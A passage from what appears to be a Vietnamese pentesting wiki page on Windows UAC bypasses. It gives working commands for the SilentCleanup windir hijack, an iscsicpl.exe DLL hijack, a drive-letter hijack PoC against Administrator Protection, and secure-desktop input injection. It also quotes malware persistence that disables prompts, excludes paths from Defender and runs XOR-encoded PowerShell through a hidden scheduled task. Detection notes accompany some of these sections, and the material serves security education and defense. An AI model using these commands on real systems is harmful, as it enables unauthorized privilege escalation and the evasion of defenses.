Sau khi được nâng quyền, mã độc thường **vô hiệu hóa các lời nhắc về sau** bằng cách đặt `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` thành `0`, rồi thực hiện thêm các bước né tránh phòng thủ (ví dụ: `Add-MpPreference -ExclusionPath C:\ProgramData`) và tạo lại cơ chế duy trì để chạy với mức toàn vẹn cao. Một tác vụ duy trì điển hình lưu **tập lệnh PowerShell được mã hóa XOR** trên đĩa rồi giải mã và thực thi trong bộ nhớ mỗi giờ:<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

Biến thể này vẫn dọn sạch trình thả mã độc và chỉ để lại các tải trọng được chuẩn bị sẵn, khiến việc phát hiện phải dựa vào giám sát hành vi chiếm quyền **`CurVer`**, hành vi can thiệp vào `ConsentPromptBehaviorAdmin`, việc tạo ngoại lệ cho Defender hoặc các tác vụ đã lên lịch giải mã PowerShell trong bộ nhớ.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>Vượt qua UAC thông qua tác vụ `SilentCleanup` (`HKCU\Environment\windir`)

`SilentCleanup` khởi chạy `cleanmgr.exe` với quyền cao nhất và mở rộng `%windir%` từ môi trường người dùng. Nếu kiểm soát được `HKCU\Environment\windir`, bạn có thể chuyển hướng phần mở rộng đó đến một lệnh bất kỳ và đạt mức toàn vẹn cao mà không cần hộp thoại xác nhận.<sup>[[8]](#references)</sup> Phương pháp này vẫn đáng để thử nghiệm trên các bản mới hơn vì UACME vẫn duy trì kỹ thuật này và các vấn đề được ghi nhận gần đây cho thấy Windows 11 24H2 có thể chỉ cần điều chỉnh nhỏ về dấu ngoặc kép.<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

Nếu tác vụ đặt đường dẫn trong dấu ngoặc kép trên bản dựng đó, hãy thử lại với tải trọng kết thúc bằng dấu ngoặc kép (ví dụ `cmd.exe"`). Luôn dọn dẹp `HKCU\Environment\windir` sau khi thử nghiệm.

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>Các cách vượt qua UAC khác

Nhiều cách vượt qua UAC kinh điển lợi dụng luồng giao diện người dùng, đối tượng COM hoặc tương tác với màn hình nền đòi hỏi **phiên tương tác đầy đủ** với nạn nhân; một shell `nc.exe` thông thường hoặc một dịch vụ chạy trong **Session 0** thường là chưa đủ.

Bạn thường có thể giải quyết vấn đề đó bằng một phiên **meterpreter** . Di chuyển sang một **tiến trình** có giá trị **Session** bằng **1**:

![Trỏ ms-settings đến một phần mở rộng tùy chỉnh (.thm) và ánh xạ phần mở rộng đó đến tải trọng của chúng ta - Các cách vượt qua UAC khác: Bạn có thể thực hiện bằng một phiên meterpreter. Di chuyển sang một tiến trình có Session...](<../../images/image (863).png>)

(_explorer.exe_ sẽ hoạt động)

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>Vượt qua UAC bằng giao diện đồ họa

Nếu có quyền truy cập vào **giao diện đồ họa, bạn chỉ cần chấp nhận lời nhắc UAC** khi nó xuất hiện; thực ra bạn không cần một cách vượt qua kỹ thuật nào. Vì vậy, có được một phiên giao diện đồ họa thường là đủ để loại bỏ trở ngại thực tế do UAC tạo ra.

Hơn nữa, nếu bạn có được một phiên giao diện đồ họa mà ai đó đang sử dụng (có thể qua RDP), thì có **một số công cụ sẽ chạy với tư cách quản trị viên** ; từ đó bạn có thể **chạy** chẳng hạn một **cmd** **trực tiếp với quyền quản trị** mà không bị UAC nhắc lại, chẳng hạn như [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif). Cách này có thể **kín đáo** hơn một chút.

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>Vượt qua UAC bằng vét cạn gây nhiều tiếng động

Nếu có thể chấp nhận gây tiếng động, một công cụ như [**ForceAdmin**](https://github.com/Chainski/ForceAdmin) có thể liên tục yêu cầu nâng quyền cho đến khi người dùng chấp nhận.

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>Tự tạo cách vượt qua - Phương pháp cơ bản để vượt qua UAC

Nếu xem **UACME** , bạn sẽ nhận thấy **nhiều cách vượt qua UAC lợi dụng kỹ thuật chiếm quyền DLL** (thường bằng cách khiến một tệp nhị phân đã được nâng quyền tải DLL do kẻ tấn công kiểm soát từ một đường dẫn có thể ghi). [Đọc nội dung này để tìm hiểu cách phát hiện lỗ hổng chiếm quyền DLL](../windows-local-privilege-escalation/dll-hijacking/index.html).

1. Tìm một tệp nhị phân có khả năng **tự động nâng quyền** (kiểm tra xem khi được thực thi, nó có chạy ở mức toàn vẹn cao hay không).
2. Dùng procmon để tìm các sự kiện "**NAME NOT FOUND**" có thể dễ bị **chiếm quyền DLL**.
3. Có thể bạn sẽ cần **ghi** DLL vào một số **đường dẫn được bảo vệ** (như C:\Windows\System32) nơi bạn không có quyền ghi. Bạn có thể khắc phục điều này bằng cách:
   1. **wusa.exe**: Windows 7, 8 và 8.1. Công cụ này cho phép giải nén nội dung của tệp CAB vào các đường dẫn được bảo vệ (vì công cụ này chạy với mức toàn vẹn cao).
   2. **IFileOperation**: Windows 10.
4. Chuẩn bị một **tập lệnh** để sao chép DLL vào đường dẫn được bảo vệ, rồi thực thi tệp nhị phân dễ bị khai thác và tự động nâng quyền.

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>Một kỹ thuật vượt qua UAC khác

Là theo dõi xem một **tệp nhị phân tự động nâng quyền** có cố **đọc** **tên/đường dẫn** của một **tệp nhị phân** hoặc **lệnh** cần được **thực thi** từ **registry** hay không (điều này đáng chú ý hơn nếu tệp nhị phân tìm thông tin này trong tệp nhị phân tìm kiếm thông tin này bên trong **HKCU**).

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>Vượt qua UAC qua `SysWOW64\iscsicpl.exe` + chiếm quyền DLL qua `PATH` của người dùng

Bản 32 bit `C:\Windows\SysWOW64\iscsicpl.exe` là một tệp nhị phân **tự động nâng quyền** có thể bị lợi dụng để tải `iscsiexe.dll` theo thứ tự tìm kiếm. Nếu bạn có thể đặt một `iscsiexe.dll` độc hại vào thư mục **mà người dùng có quyền ghi** , rồi sửa đổi `PATH` của người dùng hiện tại (chẳng hạn qua `HKCU\Environment\Path`) để hệ thống tìm kiếm trong thư mục đó, Windows có thể tải DLL của kẻ tấn công vào tiến trình `iscsicpl.exe` đã được nâng quyền **mà không hiển thị lời nhắc UAC**.<sup>[[1]](#references)[[6]](#references)</sup>

Ghi chú thực tế:
- Điều này hữu ích khi người dùng hiện tại thuộc nhóm **Administrators** nhưng đang chạy ở mức **toàn vẹn Trung bình** do UAC.
- Bản **SysWOW64** là bản liên quan đến cách vượt qua này. Hãy xem bản **System32** là một tệp nhị phân riêng biệt và xác thực hành vi của nó độc lập.
- Nguyên lý này kết hợp **tự động nâng quyền** với **chiếm quyền theo thứ tự tìm kiếm DLL**, vì vậy quy trình ProcMon được dùng để xác thực các cách vượt qua UAC khác cũng hữu ích để kiểm tra việc tải DLL còn thiếu.

Luồng tối giản:

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

Ý tưởng phát hiện:
- Cảnh báo khi có `reg add` / thao tác ghi registry vào `HKCU\Environment\Path` ngay trước khi thực thi `C:\Windows\SysWOW64\iscsicpl.exe`.
- Tìm kiếm `iscsiexe.dll` ở các vị trí **do người dùng kiểm soát** , chẳng hạn như `%TEMP%` hoặc `%LOCALAPPDATA%\Microsoft\WindowsApps`.
- Đối chiếu các lần chạy `iscsicpl.exe` với những tiến trình con bất thường hoặc việc tải DLL từ bên ngoài các thư mục Windows thông thường.

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>Nghiên cứu mới hơn nên kiểm tra riêng

Một số chuỗi khai thác sau năm 2024 không còn giống các vụ chiếm quyền registry kiểu cổ điển qua `HKCU\Software\Classes`. Ví dụ, đầu độc bộ nhớ đệm ngữ cảnh kích hoạt có thể kết hợp **định tuyến lại ổ đĩa** và **chuyển hướng DLL** để chuyển từ mức toàn vẹn trung bình lên cao thông qua các giao diện người dùng đáng tin cậy / tệp nhị phân tự động nâng quyền như `ctfmon.exe` và các mục tiêu xuất hiện sau này như `fodhelper.exe`. Thay vì sao chép PoC dài ở đây, hãy xem các ví dụ tải trọng ngắn gọn trong:

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>Chiếm quyền ký tự ổ đĩa qua ánh xạ thiết bị DOS theo từng phiên đăng nhập trong tính năng Bảo vệ quản trị viên (bản xem trước)

> [!NOTE]
> Tính đến tháng 8 năm 2026, Microsoft vẫn ghi nhận Bảo vệ quản trị viên là bản **xem trước dành cho người dùng Insider**: đợt triển khai tháng 10 năm 2025 đã bị đảo ngược và dự kiến sẽ được triển khai vào thời điểm sau. Trước khi kiểm tra các chuỗi tấn công này, hãy xác nhận rằng **Chế độ phê duyệt quản trị viên cùng tính năng Bảo vệ quản trị viên** thực sự đã được bật và thiết bị đã được khởi động lại; chỉ riêng chuỗi phiên bản 25H2 mặc định không chứng minh tính năng đang hoạt động.<sup>[[10]](#references)</sup>

Để xem toàn bộ bề mặt tấn công `RAiLaunchAdminProcess` / UIAccess trên các bản dựng xem trước Windows 11 25H2, hãy xem trang chuyên biệt:

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

“Bảo vệ quản trị viên” trong Windows 11 25H2 sử dụng mã thông báo quản trị viên bóng với các ánh xạ `\Sessions\0\DosDevices/<LUID>` theo từng phiên. Thư mục được `SeGetTokenDeviceMap` tạo theo yêu cầu khi lần đầu phân giải `\??`. Nếu kẻ tấn công mạo danh mã thông báo quản trị viên bóng chỉ ở mức **SecurityIdentification**, thư mục sẽ được tạo với kẻ tấn công là **chủ sở hữu** (kế thừa `CREATOR OWNER`), cho phép tạo liên kết ký tự ổ đĩa được ưu tiên hơn `\GLOBAL??`.<sup>[[7]](#references)</sup>

**Các bước:**

1. Từ một phiên có ít đặc quyền, gọi `RAiProcessRunOnce` để khởi chạy `runonce.exe` dưới quyền quản trị viên bóng mà không hiện lời nhắc.
2. Sao chép mã thông báo chính của tiến trình thành mã thông báo **nhận dạng** rồi mạo danh mã thông báo đó trong khi mở `\??` để buộc tạo `\Sessions\0\DosDevices/<LUID>` dưới quyền sở hữu của kẻ tấn công.
3. Tạo một liên kết tượng trưng `C:` tại đó trỏ đến vùng lưu trữ do kẻ tấn công kiểm soát; các lần truy cập hệ thống tệp tiếp theo trong phiên đó sẽ phân giải `C:` thành đường dẫn của kẻ tấn công, cho phép chiếm quyền DLL/tệp mà không cần lời nhắc.

**PoC PowerShell (NtObjectManager):**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

Trên các máy chủ chạy bản xem trước, Bảo vệ quản trị viên ghi lại các lần phê duyệt và thất bại dưới dạng sự kiện ETW **15031** và **15032** trong nhà cung cấp `Microsoft-Windows-LUA`. Các sự kiện bao gồm SID của bên yêu cầu, đường dẫn ứng dụng, kết quả, tài khoản quản trị viên được quản lý và phương thức xác thực; vì vậy, các lần thử khai thác lặp lại hoặc thao tác giao diện thất bại không thể thoát khỏi việc ghi nhận từ xa.<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>Đầu vào trên màn hình bảo mật được chuyển tiếp qua vùng bộ nhớ dùng chung có thể ghi

Một trình trợ giúp màn hình bảo mật có thể làm suy yếu lời nhắc UAC nếu người dùng có mức toàn vẹn trung bình có thể ghi vào IPC đầu vào của nó. Trong thiết kế Steam được báo cáo, `IClientSecureDesktop::BStartStreaming` khởi chạy `secure_desktop_capture.exe` với quyền SYSTEM trên `winsta0\winlogon`. Trình này cung cấp `Global\SecureDesktopInput_mem-IPCWrapper` với quyền truy cập `GENERIC_ALL` cho người dùng; trình trợ giúp đọc các mục trong vòng đệm và gọi `SendInput` trên màn hình bảo mật. Điều này khác với UIAccess hoặc việc thay đổi `PromptOnSecureDesktop`: đầu vào được chuyển tiếp bởi một tiến trình vốn đã chạy ở đó. Xem phần [khởi tạo IPC dịch vụ](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc) để biết cách ứng dụng khách truy cập trình xử lý này. <sup>[[15]](#references)[[16]](#references)</sup>

Vòng đệm có 128 ô, mỗi ô 173 byte. Bộ đếm ghi và đọc nằm tại `0x414` và `0x418`, còn ô `N` nằm tại `0x41c + 173*N`. Đặt byte đầu tiên của ô thành `0` để dùng văn bản thuần, sao chép cấu trúc `INPUT` 40 byte của Windows ngay sau đó, rồi tăng bộ đếm ghi. Đối với quản trị viên có mức toàn vẹn trung bình đang thấy lời nhắc xác nhận, thao tác nhấn rồi nhả phím `Y` trên bàn phím có thể kích hoạt nút xác nhận UAC sau khi khởi chạy một tệp thực thi yêu cầu nâng quyền; thao tác này không thể trả lời lời nhắc thông tin xác thực dành cho người dùng tiêu chuẩn. **Cổng xác nhận vẫn có hiệu lực**: trình trợ giúp chỉ chuyển tiếp đầu vào sau khi người dùng chấp thuận lời nhắc `InputEnabled` trong thời hạn ủy quyền 90 ngày hiện tại. Chỉ riêng việc ánh xạ có thể đọc/ghi không chứng minh được rằng dữ liệu đầu vào đến được lời nhắc; hãy so sánh bộ đếm đọc trước và sau một lần thử nghiệm có kiểm soát. <sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [LOLBAS: Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Tài liệu Microsoft – Cách thức hoạt động của Kiểm soát Tài khoản Người dùng](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME – Bộ sưu tập kỹ thuật vượt qua UAC](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage – Công cụ quét khả năng tương thích và khởi chạy kỹ thuật vượt qua UAC](https://github.com/rootm0s/WinPwnage)
- [5] [Nghiên cứu Checkpoint – KONNI sử dụng AI để tạo cửa hậu PowerShell](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Nghiên cứu Check Point – Chiến dịch TrueChaos: Khai thác lỗ hổng 0-day nhằm vào các mục tiêu chính phủ Đông Nam Á](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero – Vượt qua tính năng bảo vệ quản trị viên của Windows](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI – Vượt qua UAC bằng tác vụ SilentCleanup](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 – Các phương thức vượt qua Always Notify bằng UnifiedConsent, TabTip và Narrator](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn – Tính năng bảo vệ quản trị viên](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – Gọi các máy chủ RPC Windows cục bộ từ .NET](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte cải tiến CoolClient bằng rootkit nhân Windows có chữ ký](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT: Trojan Windows hoàn toàn không thể bị phát hiện, được tạo ra để do thám, đánh cắp và khủng bố](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – Vặn van](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – PoC của Vặn van](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [PoC gốc về cách vượt qua UAC của QuickAssist](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Chính sách BrowserExecutableFolder của Microsoft Edge WebView2](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero – Vượt qua tính năng bảo vệ quản trị viên bằng cách lạm dụng quyền truy cập giao diện người dùng](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
